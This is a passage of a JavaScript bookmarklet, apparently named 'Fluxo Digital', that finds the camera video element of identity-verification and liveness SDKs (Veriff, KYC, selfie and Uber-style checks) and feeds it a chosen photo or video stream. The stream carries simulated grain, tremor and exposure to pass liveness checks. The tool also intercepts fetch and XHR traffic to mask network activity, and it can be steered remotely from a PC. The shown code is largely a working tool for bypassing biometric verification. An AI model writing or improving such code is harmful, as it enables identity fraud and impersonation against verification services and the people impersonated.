    '.fd-joystick{position:relative;width:132px;height:132px;border-radius:50%;margin:4px auto;touch-action:none;',
    'cursor:grab;background:radial-gradient(circle at 50% 42%,rgba(255,255,255,.09),rgba(255,255,255,.02) 70%);',
    'border:1px solid rgba(255,255,255,.16);box-shadow:inset 0 2px 10px rgba(0,0,0,.35)}',
    '.fd-joystick:focus{outline:2px solid #5b93ff;outline-offset:2px}',
    '.fd-knob{position:absolute;left:50%;top:50%;width:40px;height:40px;margin:-20px 0 0 -20px;border-radius:50%;',
    'background:linear-gradient(180deg,#6b9dff,#3563d6);border:2px solid rgba(255,255,255,.35);',
    'box-shadow:0 4px 12px rgba(0,0,0,.5);pointer-events:none}',
    '.fd-joystick.ativo .fd-knob{box-shadow:0 0 0 8px rgba(91,147,255,.16),0 4px 12px rgba(0,0,0,.5)}',
    '.fd-grade{display:grid;grid-template-columns:repeat(3,1fr);gap:6px}',
    '.fd-metrica{background:rgba(255,255,255,.05);border:1px solid rgba(255,255,255,.08);border-radius:8px;padding:6px 7px}',
    '.fd-metrica b{display:block;font-size:14px;font-variant-numeric:tabular-nums}',
    '.fd-metrica span{opacity:.6;text-transform:uppercase;letter-spacing:.06em;font-size:9px}',
    '.fd-ok b{color:#4ad39a}.fd-aviso b{color:#f0b429}.fd-ruim b{color:#f2705f}',
    '.fd-log{margin:0;padding:7px;max-height:124px;overflow:auto;background:rgba(0,0,0,.34);',
    'border:1px solid rgba(255,255,255,.08);border-radius:9px;white-space:pre-wrap;',
    'font:10.5px/1.5 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;color:#b9c8dd}',
    '.fd-live{border-top:1px solid rgba(255,255,255,.08);background:rgba(0,0,0,.16);padding:5px 8px 7px}',
    '.fd-live-head{display:flex;align-items:center;justify-content:space-between;gap:6px;margin-bottom:4px}',
    '.fd-live-head>span{font-size:9px;letter-spacing:.14em;text-transform:uppercase;opacity:.5}',
    '.fd-live-log{max-height:76px;overflow-y:auto;background:rgba(0,0,0,.32);border:1px solid rgba(255,255,255,.08);',
    'border-radius:7px;padding:5px 7px;font:9.5px/1.4 ui-monospace,SFMono-Regular,Menlo,Consolas,monospace;color:#cbd5e1;white-space:pre-wrap}',
    '.fd-alvo{display:block;font-size:10.5px;font-family:ui-monospace,Menlo,monospace;opacity:.78;',
    'background:rgba(0,0,0,.3);border-radius:6px;padding:4px 6px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}',
    '.fd-rede{max-height:84px;overflow:auto;padding:5px 7px;background:rgba(0,0,0,.3);border-radius:8px;',
    'font:10px/1.5 ui-monospace,Menlo,monospace;color:#a9bad2;white-space:pre-wrap}',
    '.fd-selecao{flex:1;min-width:0;background:rgba(255,255,255,.07);color:#e8eef7;',
    'border:1px solid rgba(255,255,255,.16);border-radius:8px;padding:5px 6px;font-size:11.5px}',
    '.fd-switch{display:flex;align-items:center;gap:6px;font-size:11.5px;opacity:.85;cursor:pointer;flex:1}',
    '.fd-switch input{accent-color:#5b93ff}',
    '.fd-preview{width:74px;height:56px;border-radius:8px;border:1px solid rgba(255,255,255,.16);',
    'background:#0d1219;object-fit:cover;flex:0 0 auto}',
    '.fd-sec>h4{cursor:pointer;user-select:none}',
    '.fd-sec>h4:hover{opacity:.95}',
    '.fd-sec.fechada>*:not(h4){display:none}',
    '.fd-root.essencial .fd-sec:not(.core){display:none}',
    '.fd-root.fd-oculto{display:none}',
    '.fd-sel{position:fixed;left:50%;bottom:16px;transform:translateX(-50%);z-index:2147483001;',
    'display:flex;flex-direction:column;gap:8px;align-items:center;padding:12px 16px;',
    'background:rgba(18,22,30,.92);border:1px solid rgba(255,255,255,.14);border-radius:12px;',
    'box-shadow:0 8px 24px rgba(0,0,0,.4);font:12px system-ui,sans-serif;color:#e8eef7}',
    '.fd-sel-titulo{font-size:12px;opacity:.85}',
    '.fd-sel.fd-oculto{display:none}',
    '@media (max-width:639px){.fd-root{left:8px;right:8px;top:auto;bottom:8px;width:auto;',
    'max-height:52vh;border-radius:12px}}'
  ].join('\n');

  function injetarCSS(doc) {
    if (doc.getElementById('fd-css')) return;
    const s = doc.createElement('style');
    s.id = 'fd-css';
    s.setAttribute('data-fd-own', '1');
    s.textContent = CSS;
    (doc.head || doc.documentElement).appendChild(s);
  }

  function montarPainel(doc) {
    injetarCSS(doc);
    const raiz = doc.createElement('div');
    raiz.className = 'fd-root';
    raiz.setAttribute('data-fd-own', '1');
    const opcoesRes = (CONFIG.perfisCamera || []).map(function (p) {
      const sel = (p.valor === CONFIG.largura + 'x' + CONFIG.altura) ? ' selected' : '';
      return '<option value="' + p.valor + '"' + sel + '>' + p.nome + '</option>';
    }).join('');
    raiz.innerHTML = [
      '<div class="fd-head" data-fd-head>',
      '  <span class="fd-dot"></span>',
      '  <span class="fd-titulo">Fluxo Digital 🔥<small>v' + FD_VERSION + ' · ' + CONFIG.modeloCamera + ' · selfie</small></span>',
      '  <button class="fd-btn mini" data-fd-colapsar title="recolher">—</button>',
      '</div>',
      '<div class="fd-faixa">',
      '  <button class="fd-btn" data-fd-zoom-out title="Zoom menos">−</button>',
      '  <button class="fd-btn" data-fd-zoom-in title="Zoom mais">+</button>',
      '  <button class="fd-btn" data-fd-aparar title="Aparar / preencher">⤢</button>',
      '  <button class="fd-btn" data-fd-girar title="Girar 90°">⟲</button>',
      '  <button class="fd-btn" data-fd-centralizar title="Centralizar">⌖</button>',
      '  <button class="fd-btn" data-fd-restaurar title="Restaurar configuração">↺</button>',
      '</div>',
      '<div class="fd-abas">',
      '  <button class="fd-aba ativa" data-fd-aba="principal">Principal</button>',
      '  <button class="fd-aba" data-fd-aba="midia">Mídia</button>',
      '  <button class="fd-aba" data-fd-aba="camera">Câmera</button>',
      '  <button class="fd-aba" data-fd-aba="diagnostico">Diagnóstico</button>',
      '  <button class="fd-aba" data-fd-aba="logs">Logs</button>',
      '  <button class="fd-aba" data-fd-aba="config">Config</button>',
      '</div>',
      '<div class="fd-live">',
      '  <div class="fd-live-head"><span>ao vivo</span><div style="display:flex;gap:4px"><button class="fd-btn mini" data-fd-enviar-live>Enviar</button><button class="fd-btn mini" data-fd-copiar-live>Copiar logs</button></div></div>',
      '  <div class="fd-live-log" data-fd-live-log>Aguardando rede e fluxo…</div>',
      '</div>',
      '<div class="fd-corpo">',

      ' <div class="fd-tab" data-fd-tab="principal">',
      '   <div class="fd-info" data-fd-status style="margin:0 0 8px">Fluxo Digital 🔥 pronto.</div>',
      '   <div class="fd-linha" style="margin:0 0 8px;flex-wrap:wrap">',
      '     <button class="fd-btn primario" data-fd-enviar>Enviar</button>',
      '     <button class="fd-btn" data-fd-recapturar>Recapturar</button>',
      '     <button class="fd-btn" data-fd-gatilho>Acionar SDK</button>',
      '     <button class="fd-btn" data-fd-reiniciar>Reiniciar</button>',
      '   </div>',
      '   <div class="fd-info" data-fd-info>nenhuma mídia escolhida</div>',
      '   <div class="fd-preview-wrap">',
      '     <video class="fd-preview" data-fd-preview autoplay muted playsinline></video>',
      '     <div class="fd-guia-facial" data-fd-guia-facial hidden></div>',
      '   </div>',
      '   <div class="fd-linha" style="margin-top:6px">',
      '     <label class="fd-switch"><input type="checkbox" data-fd-guia> guia facial</label>',
      '     <output data-fd-guia-status style="flex:1;text-align:right;font-size:10.5px;opacity:.8">—</output>',
      '   </div>',
      '   <div class="fd-grade" data-fd-grade style="margin-top:8px"></div>',
      '   <span class="fd-alvo" data-fd-alvo style="margin-top:8px">procurando vídeo do SDK…</span>',
      ' </div>',

      ' <div class="fd-tab" data-fd-tab="midia" hidden>',
      '   <div class="fd-escolha"><input type="file" accept="image/*,video/*" data-fd-arquivo></div>',
      '   <div class="fd-zona" data-fd-zona>arraste uma foto/vídeo aqui · ou ⌘/Ctrl+V para colar</div>',
      '   <div class="fd-linha" style="margin-top:8px">',
      '     <button class="fd-btn" data-fd-limpar>Soltar mídia</button>',
      '   </div>',
      '   <div class="fd-info" data-fd-info-tecnica>—</div>',
      '   <div class="fd-joystick" data-fd-js tabindex="0" role="application" aria-label="Joystick">',
      '     <div class="fd-knob" data-fd-knob></div></div>',
      '   <div class="fd-linha"><label>Zoom</label><input type="range" class="fd-rng" min="0.6" max="4" step="0.02" value="1" data-fd-zoom>',
      '     <output data-fd-zoom-out>1,00×</output></div>',
      '   <div class="fd-linha"><label>Posição</label><output data-fd-pan>0,00 · 0,00</output></div>',
      '   <div class="fd-info">← ↑ → ↓ mover · +/− zoom · 0 centraliza · Ctrl/⌘+Enter envia</div>',
      ' </div>',

      ' <div class="fd-tab" data-fd-tab="camera" hidden>',
      '   <div class="fd-linha">',
      '     <button class="fd-btn primario" data-fd-camera-iniciar>Ativar câmera</button>',
      '     <button class="fd-btn" data-fd-camera-parar>Encerrar</button>',
      '   </div>',
      '   <div class="fd-linha">',
      '     <label>Dispositivo</label><select class="fd-selecao" data-fd-camera-dispositivo></select>',
      '   </div>',
      '   <div class="fd-preview-wrap">',
      '     <video class="fd-preview" data-fd-camera-video autoplay muted playsinline></video>',
      '   </div>',
      '   <div class="fd-info" data-fd-camera-info>câmera inativa</div>',
      ' </div>',

      ' <div class="fd-tab" data-fd-tab="diagnostico" hidden>',
      '   <div class="fd-info" data-fd-diag-resumo>sem erros registrados</div>',
      '   <div class="fd-info" data-fd-etapa style="margin-top:6px">etapa: —</div>',
      '   <div class="fd-rede" data-fd-rede style="margin-top:6px">nenhuma requisição interceptada ainda</div>',
      '   <div class="fd-log" data-fd-diag-recentes style="margin-top:6px"></div>',
      ' </div>',

      ' <div class="fd-tab" data-fd-tab="logs" hidden>',
      '   <div class="fd-linha" style="margin:0 0 6px;flex-wrap:wrap">',
      '     <button class="fd-btn mini" data-fd-copiar>Copiar logs</button>',
      '     <button class="fd-btn mini" data-fd-limpar-log>Limpar</button>',
      '     <button class="fd-btn mini" data-fd-exportar-json>JSON</button>',
      '     <button class="fd-btn mini" data-fd-exportar-txt>TXT</button>',
      '   </div>',
      '   <div class="fd-linha" style="margin:0 0 6px;flex-wrap:wrap">',
      '     <label class="fd-switch"><input type="checkbox" data-fd-logs-completos> logs completos</label>',
      '     <label class="fd-switch"><input type="checkbox" data-fd-ler-tela> ler tela do SDK</label>',
      '   </div>',
      '   <div class="fd-log" data-fd-log></div>',
      ' </div>',

      ' <div class="fd-tab" data-fd-tab="config" hidden>',
      '   <div class="fd-linha"><label>Grão</label><input type="range" class="fd-rng" min="0" max="48" step="1" value="' + CONFIG.grain + '" data-fd-grain>',
      '     <output data-fd-grain-out>' + CONFIG.grain + '</output></div>',
      '   <div class="fd-linha"><label>Tremor</label><input type="range" class="fd-rng" min="' + PADRAO.tremorMin + '" max="' + PADRAO.tremorMax + '" step="1" value="' + PADRAO.tremorMax + '" data-fd-tremor>',
      '     <output data-fd-tremor-out>' + PADRAO.tremorMax + 'px</output></div>',
      '   <div class="fd-linha"><label>Exposição</label><input type="range" class="fd-rng" min="1" max="6" step="1" value="3" data-fd-exp>',
      '     <output data-fd-exp-out>0,03</output></div>',
      '   <div class="fd-linha"><label>Quadros</label><input type="range" class="fd-rng" min="12" max="60" step="1" value="' + CONFIG.fps + '" data-fd-fps>',
      '     <output data-fd-fps-out>' + CONFIG.fps + '</output></div>',
      '   <div class="fd-linha"><label>Saída</label><select class="fd-selecao" data-fd-res>',
      '     ' + opcoesRes,
      '   </select></div>',
      '   <div class="fd-linha"><label>Modo rede</label><select class="fd-selecao" data-fd-modo>',
      '     <option value="seletivo">seletivo</option>',
      '     <option value="tudo">tudo</option>',
      '     <option value="passagem">passagem</option>',
      '   </select></div>',
      '   <div class="fd-linha">',
      '     <label class="fd-switch"><input type="checkbox" data-fd-vinheta' + (CONFIG.vinheta ? ' checked' : '') + '> vinheta</label>',
      '     <label class="fd-switch"><input type="checkbox" data-fd-auto checked> auto-resgate</label>',
      '   </div>',
      ' </div>',

      '</div>'
    ].join('\n');
    doc.body.appendChild(raiz);
    return { raiz: raiz, q: function (s) { return raiz.querySelector(s); } };
  }

  /* ═══ JOYSTICK ═══ */

  class Joystick {
    constructor(alvo, knob, aoMover) {
      this.alvo = alvo;
      this.knob = knob;
      this.aoMover = aoMover;
      this.x = 0; this.y = 0;
      this.arrastando = false;
      this.id = null;

      const raio = () => Math.max(16, alvo.clientWidth / 2 - 20);

      const definir = (nx, ny) => {
        const d = Math.sqrt(nx * nx + ny * ny);
        if (d > 1) { nx /= d; ny /= d; }
        this.x = nx; this.y = ny;
        const r = raio();
        knob.style.transform = 'translate(' + (nx * r).toFixed(1) + 'px,' + (ny * r).toFixed(1) + 'px)';
        this.aoMover(nx, ny, null);
      };

      const deEvento = (e) => {
        const b = alvo.getBoundingClientRect();
        definir((e.clientX - (b.left + b.width / 2)) / raio(),
                (e.clientY - (b.top + b.height / 2)) / raio());
      };

      alvo.addEventListener('pointerdown', (e) => {
        this.arrastando = true; this.id = e.pointerId;
        alvo.classList.add('ativo');
        try { alvo.setPointerCapture(e.pointerId); } catch (er) {}
        alvo.focus();
        deEvento(e);
        e.preventDefault();
      });
      alvo.addEventListener('pointermove', (e) => {
        if (!this.arrastando || e.pointerId !== this.id) return;
        deEvento(e);
      });
      const soltar = (e) => {
        if (!this.arrastando) return;
        this.arrastando = false; this.id = null;
        alvo.classList.remove('ativo');
        try { alvo.releasePointerCapture(e.pointerId); } catch (er) {}
      };
      alvo.addEventListener('pointerup', soltar);
      alvo.addEventListener('pointercancel', soltar);
      alvo.addEventListener('dblclick', () => definir(0, 0));
      alvo.addEventListener('wheel', (e) => {
        e.preventDefault();
        this.aoMover(this.x, this.y, e.deltaY < 0 ? 0.06 : -0.06);
      }, { passive: false });
      alvo.addEventListener('keydown', (e) => {
        const passo = e.shiftKey ? 0.25 : 0.08;
        if (e.key === 'ArrowLeft') definir(this.x - passo, this.y);
        else if (e.key === 'ArrowRight') definir(this.x + passo, this.y);
        else if (e.key === 'ArrowUp') definir(this.x, this.y - passo);
        else if (e.key === 'ArrowDown') definir(this.x, this.y + passo);
        else if (e.key === '0') definir(0, 0);
        else return;
        e.preventDefault();
      });

      this.definir = definir;
      this.centro = () => definir(0, 0);
    }
  }

  /* ═══ 9 · INJETOR (MutationObserver resiliente) ═══ */

  const Injetor = {
    observer: null,
    observados: [],
    fila: null,
    agendado: false,
    ultimaVarredura: 0,
    ultimaSombra: 0,
    ultimoAlvo: null,
    watchdog: null,
    autoResgate: true,

    iniciar() {
      const self = this;
      this.fila = new Set();

      const construir = (alvo) => {
        const obs = new MutationObserver((lista) => {
          /* lote por frame: nenhuma mutation acorda varredura síncrona */
          for (let i = 0; i < lista.length; i++) {
            const t = lista[i].target;
            if (t && t.nodeType === 1) self.fila.add(t);
          }
          if (!self.agendado) {
            self.agendado = true;
            if (global.requestAnimationFrame) global.requestAnimationFrame(() => { self.agendado = false; self.processar(); });
            else setTimeout(() => { self.agendado = false; self.processar(); }, 16);
          }
        });
        obs.observe(alvo, {
          childList: true, subtree: true,
          attributes: true, attributeFilter: ['src', 'srcset', 'class', 'style', 'autoplay', 'playsinline']
        });
        this.observados.push(obs);
        return obs;
      };

      this.observadorPrincipal = construir(global.document.documentElement);

      /* watchdog: SPA recriando o root, observer morto, vídeo removido */
      this.watchdog = setInterval(() => {
        if (!self.autoResgate) return;
        if (Date.now() - self.ultimaVarredura > CONFIG.watchdogMs * 6) {
          // desconecta observadores antigos antes de reconstruir (evita acúmulo/CPU)
          for (let i = 0; i < self.observados.length; i++) {
            try { self.observados[i].disconnect(); } catch (e) {}
          }
          self.observados = [];
          try { self.observadorPrincipal = construir(global.document.documentElement); } catch (e) {}
          log('Fluxo Digital · watchdog reconstruiu o MutationObserver.');
        }
        if (Date.now() - self.ultimaVarredura > CONFIG.protecaoMs) self.varrer(false);
      }, CONFIG.protecaoMs);

      this.varrer(true);
    },

    processar() {
      if (!this.fila || this.fila.size === 0) { this.varrer(false); return; }
      const alvos = Array.from(this.fila).slice(0, 24);
      this.fila.clear();
      let relevantes = 0;
      for (let i = 0; i < alvos.length; i++) {
        const n = alvos[i];
        if (n.closest && n.closest('[data-fd-own]')) continue;      /* anti-laço */
        relevantes++;
        if (n.tagName === 'VIDEO' || (n.querySelectorAll && n.querySelectorAll('video').length)) {
          this.varrer(false);
          return;
        }
      }
      if (!relevantes) this.varrer(false);
    },

    /** Acha o vídeo do SDK e alimenta com o nosso stream. */
    varrer(forcar) {
      this.ultimaVarredura = Date.now();
      const doc = global.document;
      if (!doc) return;

      /* se a SPA matou o alvo anterior, limpa a marca e reescolhe */
      if (this.ultimoAlvo && !this.ultimoAlvo.isConnected) {
        try { this.ultimoAlvo.removeAttribute('data-fd-injetado'); } catch (e) {}
        this.ultimoAlvo = null;
      }

      const nota = (v) => {
        if (v.getAttribute('data-fd-injetado')) return 0;
        if (v.closest('[data-fd-own]')) return -1;                  /* é o nosso preview */
        const vizinhos = ((v.parentElement && (v.parentElement.className + ' ' + v.parentElement.id)) || '') +
                         ' ' + (v.id || '') + ' ' + (v.getAttribute('data-testid') || '') +
                         ' ' + (v.getAttribute('class') || '');
        let n = 1;
        if (/veriff|liveness|camera|capture|face|selfie|kyc|uber|sdk/i.test(vizinhos)) n += 4;
        const r = v.getBoundingClientRect();
        if (r.width >= 240 && r.height >= 180) n += 3;
        else if (r.width * r.height > 40000) n += 2;
        if (!v.src && !v.srcObject) n += 1;
        if (v.hasAttribute('autoplay') || v.hasAttribute('playsinline')) n += 1;
        return n;
      };

      let melhor = null, melhorNota = 0.5;
      const candidatos = doc.querySelectorAll('video');
      for (let i = 0; i < candidatos.length; i++) {
        const n = nota(candidatos[i]);
        if (n > melhorNota) { melhorNota = n; melhor = candidatos[i]; }
      }

      /* iframes: o player pode viver num iframe (mesma origem) — o scanner
         principal não atravessa, então varremos o contentDocument de cada um */
      const iframes = doc.querySelectorAll('iframe');
      for (let i = 0; i < iframes.length; i++) {
        let fdoc = null;
        try { fdoc = iframes[i].contentDocument; } catch (e) { fdoc = null; }
        if (!fdoc) continue;                       /* cross-origin: inacessível */
        const vids = fdoc.querySelectorAll('video');
        for (let k = 0; k < vids.length; k++) {
          const n = nota(vids[k]) + 1;
          if (n > melhorNota) { melhorNota = n; melhor = vids[k]; }
        }
      }

      /* shadow roots: o observer não atravessa, então varremos (com throttle) */
      const agora = Date.now();
      if (forcar || agora - this.ultimaSombra > CONFIG.watchdogMs) {
        this.ultimaSombra = agora;
        const todos = doc.querySelectorAll('*');
        for (let i = 0; i < todos.length; i++) {
          const sr = todos[i].shadowRoot;
          if (!sr) continue;
          let visto = false;
          for (let k = 0; k < this.observados.length; k++) {
            if (this.observados[k].__fdSr === sr) { visto = true; break; }
          }
          if (!visto) {
            try {
              const obs = new MutationObserver(() => this.varrer(false));
              obs.__fdSr = sr;
              obs.observe(sr, { childList: true, subtree: true });
              this.observados.push(obs);
            } catch (e) {}
          }
          const v = sr.querySelector('video');
          if (v) {
            const n = nota(v) + 1.5;
            if (n > melhorNota) { melhorNota = n; melhor = v; }
          }
        }
      }

      if (!melhor) {
        if (forcar) {
          log('⏳ aguardando o SDK criar um <video>… se travar aqui, o SDK ainda não montou o player de captura.');
        }
        return;
      }

      if (aguardandoMidia) return;   // aguarda a mídia real — não injeta o placeholder no SDK

      /* Modo observação: apenas identifica o vídeo do SDK e registra — a câmera
         real do aparelho é preservada (nenhum stream é atribuído ao <video>). */
      if (CONFIG.modoObservacao) {
        const mudou = melhor !== this.ultimoAlvo;
        this.ultimoAlvo = melhor;
        if (mudou) {
          log('👁 [observação] vídeo do SDK detectado (' + (melhor.videoWidth || '?') + '×' + (melhor.videoHeight || '?') + ') — câmera real preservada.');
        }
        return;
      }

      if (Stream.anexar(melhor)) {
        melhor.setAttribute('data-fd-injetado', '1');
        const mudou = melhor !== this.ultimoAlvo;
        this.ultimoAlvo = melhor;
        if (mudou) {
          log('📺 vídeo do SDK alimentado pelo stream (' +
              (melhor.videoWidth || '?') + '×' + (melhor.videoHeight || '?') + ').');
        }
      }
    },

    parar() {
      if (this.watchdog) clearInterval(this.watchdog);
      this.watchdog = null;
      this.observados.forEach((o) => { try { o.disconnect(); } catch (e) {} });
      this.observados = [];
    }
  };

  /* ═══ 10 · LIGAÇÃO DE TUDO ═══ */

  function boot() {
    /* inicialização idempotente: nunca roda duas vezes na mesma página */
    if (global.FluxoDigital && global.FluxoDigital._iniciado) return global.FluxoDigital;

    const doc = global.document;
    if (!doc || !doc.body) {
      DiagnosticoPro.critico('boot', 'document.body indisponível no momento do boot.', null);
      return null;
    }

    const motor = new MotorCMOS();
    Stream.abrir(motor.saida);
    log('🎥 stream aberto via captureStream(' + CONFIG.fps + ') · saída ' + CONFIG.largura + '×' + CONFIG.altura + ' · sem RTCPeerConnection.');

    /* ── modo de operação ──
       Observação (padrão): o script só OBSERVA e registra — não mascara a rede,
       não substitui o vídeo da câmera real e não força envio. Ideal para testes
       reais. 'Ativo' habilita a injeção de mídia + máscara de rede. */
    const observacao = !!CONFIG.modoObservacao;
    log('🔍 modo de operação: ' + (observacao ? 'OBSERVAÇÃO (só registra; câmera real preservada)' : 'ATIVO (injeção + máscara de rede)') + '.');

    const definirModo = (valor) => {
      const obs = valor === 'ativo' ? false : (valor === 'observacao' || valor === 'observação' ? true : !!valor);
      CONFIG.modoObservacao = obs;
      if (obs) Injetor.ultimoAlvo = null;
      log('🔀 modo de operação: ' + (obs ? 'observação (sem máscara/substituição)' : 'ativo (injeção + máscara de rede)') + '.');
      DiagnosticoPro.info('modo', 'modo de operação alterado', { modo: obs ? 'observacao' : 'ativo' });
    };

    instalarFetch();
    instalarXHR();
    instalarExtras(observacao);

    const painel = montarPainel(doc);
    const q = painel.q;

    /* ── modo remoto (painel web no PC + túnel) ── */
    const remotoBase = String(global.FD_REMOTO_URL || '').replace(/\/+$/, '');
    const remotoToken = String(global.FD_REMOTO_TOKEN || '');
    const modoRemoto = !!remotoBase;
    const fetchReal = (global.fetch && global.fetch.__fluxoDigital)
      ? global.fetch.__fluxoDigital.bind(global)
      : (global.fetch ? global.fetch.bind(global) : null);
    const ocultarPainel = () => { painel.raiz.classList.add('fd-oculto'); };
    const mostrarPainel = () => { painel.raiz.classList.remove('fd-oculto'); };
    let seletorRemoto = null;
    const ocultarSeletor = () => { if (seletorRemoto) seletorRemoto.classList.add('fd-oculto'); };
    const mostrarConfirmar = () => {
      if (!seletorRemoto) return;
      const bE = seletorRemoto.querySelector('[data-fd-escolher]');
      const bC = seletorRemoto.querySelector('[data-fd-confirmar]');
      const bT = seletorRemoto.querySelector('[data-fd-trocar]');
      const tit = seletorRemoto.querySelector('.fd-sel-titulo');
      if (bE) bE.style.display = 'none';
      if (bC) bC.style.display = '';
      if (bT) bT.style.display = '';
      if (tit) tit.textContent = 'Mídia pronta — ajuste no PC ou confirme aqui';
    };
    if (modoRemoto) {
      /* celular (modo remoto): sempre mostra um seletor mínimo de confirmação —
         o painel completo fica só no PC. Assim o operador vê na hora que o
         bookmarklet funcionou (feedback visual), mesmo antes de injetar mídia. */
      ocultarPainel();
      const sel = doc.createElement('div');
      sel.className = 'fd-sel';
      sel.setAttribute('data-fd-own', '1');
      sel.innerHTML = '<div class="fd-sel-titulo">🟢 Fluxo Digital conectado — aguardando o PC</div>' +
                      '<div style="display:flex;gap:6px;align-items:center;flex-wrap:wrap;justify-content:center">' +
                      '<button class="fd-btn primario" data-fd-escolher type="button">📷 Escolher foto ou vídeo</button>' +
                      '<button class="fd-btn primario" data-fd-confirmar type="button" style="display:none">✅ Confirmar envio</button>' +
                      '<button class="fd-btn" data-fd-trocar type="button" style="display:none">↺ Trocar</button>' +
                      '</div>' +
                      '<input type="file" accept="image/*,video/*" style="display:none">';
      doc.body.appendChild(sel);
      const inpSel = sel.querySelector('input[type=file]');
      sel.querySelector('[data-fd-escolher]').addEventListener('click', () => {
        if (inpSel) inpSel.click();
      });
      sel.querySelector('[data-fd-trocar]').addEventListener('click', () => {
        if (inpSel) inpSel.click();
      });
      sel.querySelector('[data-fd-confirmar]').addEventListener('click', () => {
        const b = sel.querySelector('[data-fd-confirmar]');
        log('👆 confirmação manual no celular — enviando…');
        estadoBotao(b, 'carregando', 'Enviando…');
        enviar()
          .then(() => {
            const ok = FluxoEstado.etapa !== 'falha';
            estadoBotao(b, ok ? 'ok' : 'erro', ok ? '✓ Concluído' : '✗ Erro');
            setTimeout(() => estadoBotao(b, null, '✅ Confirmar envio'), 2600);
          })
          .catch(function (er) {
            log('❌ envio manual falhou: ' + ((er && er.message) || er));
            estadoBotao(b, 'erro', '✗ Erro');
            setTimeout(() => estadoBotao(b, null, '✅ Confirmar envio'), 2600);
          });
      });
      inpSel.addEventListener('change', (e) => {
        const f = e.target.files && e.target.files[0];
        if (f) usarArquivo(f);
      });
      seletorRemoto = sel;
    }

    /* ── log em lote (rAF) ── */
    const filaLog = [];
    const historicoLog = [];
    let logAgendado = false;
    let logsCompletos = false;
    const renderLog = (caixa) => {
      if (!caixa) return;
      const inicio = logsCompletos ? 0 : Math.max(0, historicoLog.length - 60);
      let html = '';
      for (let i = inicio; i < historicoLog.length; i++) {
        html += '<div>' + historicoLog[i].replace(/&/g, '&amp;').replace(/</g, '&lt;') + '</div>';
      }
      caixa.innerHTML = html;
      caixa.scrollTop = caixa.scrollHeight;
    };
    const flushLog = () => {
      logAgendado = false;
      const caixa = q('[data-fd-log]');
      if (!caixa || !filaLog.length) { filaLog.length = 0; return; }
      for (let i = 0; i < filaLog.length; i++) {
        const linha = filaLog[i];
        const ult = historicoLog[historicoLog.length - 1];
        /* colapsa linhas idênticas consecutivas (sem spam): atualiza o contador no lugar */
        if (ult && ult === linha) {
          historicoLog[historicoLog.length - 1] = linha + '  ×2';
        } else if (ult && ult.slice(0, linha.length + 3) === linha + '  ×') {
          const n = parseInt(ult.slice(linha.length + 3), 10) || 1;
          historicoLog[historicoLog.length - 1] = linha + '  ×' + (n + 1);
        } else {
          historicoLog.push(linha);
          if (historicoLog.length > 800) historicoLog.shift();
        }
      }
      filaLog.length = 0;
      renderLog(caixa);
    };

    /* ── HUD a CONFIG.hudHz, só textContent ── */
    const grade = q('[data-fd-grade]');
    const celulas = {};
    [['fps', 'fps reais'], ['delta', 'Δ entre quadros'], ['sigma', 'σ luminância'],
     ['tremor', 'tremor px'], ['expo', 'exposição α'], ['frames', 'quadros']]
      .forEach((par) => {
        const d = doc.createElement('div');
        d.className = 'fd-metrica';
        d.innerHTML = '<b>—</b><span>' + par[1] + '</span>';
        grade.appendChild(d);
        celulas[par[0]] = d.firstChild;
      });

    let hudSuspenso = false;
    const escrever = (chave, texto, classe) => {
      const el = celulas[chave];
      if (!el) return;
      if (el.textContent !== texto) el.textContent = texto;
      const alvo = el.parentNode;
      const cls = 'fd-metrica' + (classe ? ' ' + classe : '');
      if (alvo.className !== cls) alvo.className = cls;
    };

    const elRede = q('[data-fd-rede]');
    const elAlvo = q('[data-fd-alvo]');

    const hud = () => {
      if (hudSuspenso) return;

      const fps = motor.fps || 0;
      escrever('fps', umDecimal(fps), fps > CONFIG.fps * 0.7 ? 'fd-ok' : (fps > 12 ? 'fd-aviso' : 'fd-ruim'));
      escrever('delta', motor.delta == null ? '—' : doisDecimais(motor.delta),
               motor.delta == null ? '' : (motor.delta >= CONFIG.deltaMinimo ? 'fd-ok' : 'fd-aviso'));
      escrever('sigma', motor.sigma ? umDecimal(motor.sigma) : '—',
               motor.sigma >= CONFIG.sigmaMinimo ? 'fd-ok' : 'fd-aviso');
      const amp = motor.oscilador.amplitude || 0;
      escrever('tremor', umDecimal(amp),
               (amp >= PADRAO.tremorMin - 0.5 && amp <= PADRAO.tremorMax * 1.5) ? 'fd-ok' : 'fd-aviso');
      escrever('expo', doisDecimais(motor.oscilador.alpha), 'fd-ok');
      escrever('frames', String(motor.frame));

      if (elRede) {
        const visiveis = Rede.registros.filter((r) => !r.silencioso).slice(-8).reverse();
        const linhas = visiveis.map((r) =>
          r.metodo + ' ' + r.url.replace(/^https?:\/\/[^/]+/, '').slice(0, 56) + ' → ' + r.regra
        );
        if (Rede.silenciosos) linhas.push('… +' + Rede.silenciosos + ' telemetria(s) silenciosa(s)');
        const novo = linhas.length ? linhas.join('\n') : 'nenhuma requisição interceptada ainda';
        if (elRede.textContent !== novo) elRede.textContent = novo;
      }
      if (elAlvo) {
        const v = Injetor.ultimoAlvo;
        let texto = 'procurando vídeo do SDK…';
        if (v) {
          const rotulo = v.id ? '#' + v.id : (v.getAttribute('data-testid') ||
                         (v.getAttribute('class') || '').split(/\s+/)[0] || v.tagName.toLowerCase());
          texto = 'SDK <video' + rotulo + '> ' + (v.videoWidth || '?') + '×' + (v.videoHeight || '?') +
                  ' · trilha ' + (Stream.trilha ? Stream.trilha.readyState : '—') +
                  ' · srcObject direto';
        }
        if (elAlvo.textContent !== texto) elAlvo.textContent = texto;
      }
    };
    setInterval(hud, Math.round(1000 / CONFIG.hudHz));

    /* ── observador de "carregando" do SDK ── */
    let sdkCarregando = false;
    let ultimoAvisoCarregando = 0;
    const detectarSdkCarregando = () => {
      try {
        const marcadores = doc.querySelectorAll('[role=status],[role=progressbar],[aria-busy="true"],[class*=spinner],[class*=loading],[class*=loader]');
        for (let i = 0; i < marcadores.length; i++) {
          const el = marcadores[i];
          if (el.closest && el.closest('[data-fd-own]')) continue;
          const r = el.getBoundingClientRect();
          if (r.width > 0 && r.height > 0) return true;
        }
        const termos = ['carregando', 'processing', 'loading', 'aguarde', 'enviando', 'verificando', 'processando'];
        const folhas = doc.body.querySelectorAll('button,div,span,p,strong,h1,h2,h3,h4');
        for (let i = 0; i < folhas.length; i++) {
          const el = folhas[i];
          if (el.closest && el.closest('[data-fd-own]')) continue;
          if (el.childElementCount) continue;
          const t = (el.textContent || '').trim().toLowerCase();
          if (!t || t.length > 30) continue;
